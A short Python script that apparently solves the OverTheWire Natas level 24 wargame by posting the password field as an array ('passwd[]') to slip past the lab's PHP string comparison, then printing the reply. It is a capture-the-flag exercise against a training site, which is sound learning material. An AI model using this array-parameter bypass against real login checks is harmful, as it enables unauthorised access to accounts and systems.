import requests

URL = "http://natas24.natas.labs.overthewire.org"
AUTH = ("natas24", "<password>")

def guess_password(password):
    response = requests.post(url=URL, auth=AUTH, data={"passwd[]": password})
    print(response.text)

guess_password("")